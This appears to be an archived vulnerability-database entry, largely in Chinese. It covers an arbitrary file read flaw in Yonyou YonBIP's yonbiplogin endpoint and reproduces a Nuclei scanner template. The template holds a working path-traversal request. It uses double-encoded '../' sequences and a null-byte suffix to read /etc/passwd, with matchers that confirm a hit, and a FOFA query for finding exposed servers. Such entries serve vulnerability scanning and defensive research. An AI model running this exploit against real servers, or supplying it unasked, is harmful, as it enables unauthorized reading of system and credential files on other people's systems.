---
title: 'yonyou-yonbip-lfi: YonBIP - Arbitrary File Read'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: yonyou-yonbip-lfi
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-yonbip-lfi.yaml
biupoc_url: https://poc.biu.life/ti/ma9DJ-qx5I4lC8x5TtDsCxsvccaeYUhxUtKnhtCObT7XQxJTyFJtFD9t2HDlzdCiB_QZlX133uJc0y4wN0qnF56bvX1bAek
references:
- https://nvd.nist.gov/vuln/detail/CVE-2023-51926
- https://s4e.io/tools/yonbip-arbitrary-file-read
- https://app.opencve.io/cve/?product=yonbip&vendor=yonyou
- https://www.tenable.com/cve/CVE-2023-51926
- https://feedly.com/cve/vendors/yonyou
- https://www.greynoise.io/resources/noiseletter-february-2026
- https://vuldb.com/?submit.549269
- https://github.com/cxcxcxcxcxcxcxc/cxcxcxcxcxcxcxc/blob/main/cxcxcxcxcxc/about/51926.txt
---

# yonyou-yonbip-lfi: YonBIP - Arbitrary File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ma9DJ-qx5I4lC8x5TtDsCxsvccaeYUhxUtKnhtCObT7XQxJTyFJtFD9t2HDlzdCiB_QZlX133uJc0y4wN0qnF56bvX1bAek) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：yonyou-yonbip-lfi
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is an arbitrary file reading vulnerability in yonbiplogin, the advanced version of YonBIP

## PoC

```yaml
id: yonyou-yonbip-lfi

info:
  name: YonBIP - Arbitrary File Read
  author: l1b3r
  severity: high
  description: |
    There is an arbitrary file reading vulnerability in yonbiplogin, the advanced version of YonBIP
  reference:
    - https://github.com/wy876/POC/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BYonBIP%E9%AB%98%E7%BA%A7%E7%89%88yonbiplogin%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
  classification:
    cwe-id: CWE-23,CWE-73
  metadata:
    verified: true
    max-request: 1
    fofa-query: title="YonBIP" || title="数字化工作台"
  tags: yonyou,yonbip,lfi,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/iuap-apcom-workbench/ucf-wh/yonbiplogin/..%252F..%252F..%252F..%252F..%252F..%252F..%252F..%252F..%252F..%252Fetc%252Fpasswd%2500.png.js"

    matchers:
      - type: dsl
        dsl:
          - "regex('root:.*:0:0:', body)"
          - 'contains(content_type, "application/javascript")'
          - "status_code == 200"
        condition: and
# digest: 490a0046304402200b49e7a86b40cf72f28e80e4bf2372aa9f67be7f5f24d7b49dbeea4f9d286edb02206c8058f92b5d4480f78b806d508e7c560160355f1da0c12e2e87723ca1dcbea7:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_yonyou-yonbip-lfi-yonbip-arbitrary-file-read.yaml`](../../pocs/2025/2025_yonyou-yonbip-lfi-yonbip-arbitrary-file-read.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-yonbip-lfi.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2023-51926
- https://s4e.io/tools/yonbip-arbitrary-file-read
- https://app.opencve.io/cve/?product=yonbip&vendor=yonyou
- https://www.tenable.com/cve/CVE-2023-51926
- https://feedly.com/cve/vendors/yonyou
- https://www.greynoise.io/resources/noiseletter-february-2026
- https://vuldb.com/?submit.549269
- https://github.com/cxcxcxcxcxcxcxc/cxcxcxcxcxcxcxc/blob/main/cxcxcxcxcxc/about/51926.txt
